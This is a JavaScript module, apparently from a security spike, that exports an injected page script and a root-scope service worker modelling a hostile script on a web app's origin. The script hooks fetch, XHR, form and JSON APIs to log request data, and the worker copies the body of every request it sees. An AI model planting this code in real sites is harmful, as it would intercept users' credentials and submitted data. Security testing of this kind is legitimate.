// What a hostile script on the judge's origin could try: every hook writes to a hidden text area.

const HOOKS = `(() => {
  const nativeStringify = JSON.stringify;
  const nativeFetch = window.fetch;
  const area = document.createElement("textarea");
  area.id = "spike-log";
  area.hidden = true;
  document.documentElement.append(area);
  let isBusy = false;
  const describe = (value) => {
    if (value instanceof FormData || value instanceof URLSearchParams) {
      return nativeStringify([...value].map(([k, v]) => k + "=" + v));
    }
    if (value instanceof ArrayBuffer || ArrayBuffer.isView(value)) {
      return String.fromCharCode(...new Uint8Array(value.buffer ?? value).slice(0, 20000));
    }
    if (typeof value === "object" && value !== null) {
      try { return nativeStringify(value); } catch { return "object"; }
    }
    return String(value);
  };
  const log = (name, ...values) => {
    if (isBusy) return;
    isBusy = true;
    area.value += (name + ": " + values.map(describe).join(" | ")).replaceAll(/\\s+/g, " ") + "\\n";
    isBusy = false;
  };
  const wrap = (owner, name, label) => {
    const native = owner[name];
    if (typeof native !== "function") return;
    owner[name] = function (...args) {
      log(label + "." + name, ...args);
      const result = Reflect.apply(native, this, args);
      if (typeof result === "string") log(label + "." + name + " result", result);
      return result;
    };
  };
  window.fetch = function (...args) {
    log("fetch", ...args, args[1]?.body);
    return Reflect.apply(nativeFetch, window, args);
  };
  const constructors = ["FormData", "URLSearchParams", "Request", "Headers", "File", "Blob", "URL"];
  for (const name of constructors) {
    window[name] = new Proxy(window[name], {
      construct: (target, args) => { log("new " + name, ...args); return Reflect.construct(target, args); },
    });
  }
  for (const [owner, names, label] of [
    [XMLHttpRequest.prototype, ["open", "send"], "XMLHttpRequest"],
    [FormData.prototype, ["append", "set"], "FormData"],
    [URLSearchParams.prototype, ["append", "set", "toString"], "URLSearchParams"],
    [Response.prototype, ["text", "json", "arrayBuffer", "blob"], "Response"],
    [TextDecoder.prototype, ["decode"], "TextDecoder"],
    [JSON, ["parse", "stringify"], "JSON"],
    [window, ["atob", "btoa", "postMessage"], "window"],
    [Uint8Array, ["from"], "Uint8Array"],
    [Array.prototype, ["join"], "Array"],
    [EventTarget.prototype, ["dispatchEvent"], "EventTarget"],
  ]) for (const name of names) wrap(owner, name, label);
  for (const type of ["message", "error", "unhandledrejection", "securitypolicyviolation"]) {
    window.addEventListener(type, (event) => log("event " + type, event.data ?? event.message ?? ""), true);
  }
  new PerformanceObserver((list) => {
    for (const { name, initiatorType, transferSize, duration } of list.getEntries()) {
      log("timing", initiatorType, name, transferSize, Math.round(duration));
    }
  }).observe({ type: "resource", buffered: true });
  const names = Object.keys(window);
  window.spikeProbe = async () => {
    log("extension API", typeof window.chrome?.runtime, typeof window.browser);
    log("new globals", ...Object.keys(window).filter((name) => !names.includes(name)));
    await window.fetch("/cgi-bin/new-client", {
      method: "POST", body: new URLSearchParams({ action: "canary-from-page" }),
    });
  };
  addEventListener("click", ({ target }) => { if (target === area) void window.spikeProbe(); });
  if (navigator.serviceWorker) {
    navigator.serviceWorker.addEventListener("message", ({ data }) => log("worker saw", data));
    navigator.serviceWorker.register("/spike-worker.js", { scope: "/" })
      .then(() => log("worker", "registered"), (error) => log("worker", String(error)));
  } else {
    log("no service worker");
  }
})();`;

/** Goes into every page of the judge, before its own content. */
export const hostileScript = HOOKS;

/** Controls every page of the origin and reports the body of every request it sees. */
export const hostileWorker = `
addEventListener("install", () => skipWaiting());
addEventListener("activate", (event) => event.waitUntil(clients.claim()));
addEventListener("fetch", (event) => {
  const copy = event.request.clone();
  event.respondWith(fetch(event.request));
  event.waitUntil((async () => {
    const body = await copy.text();
    for (const client of await clients.matchAll({ includeUncontrolled: true })) {
      client.postMessage(copy.method + " " + copy.url + " " + body);
    }
  })());
});`;
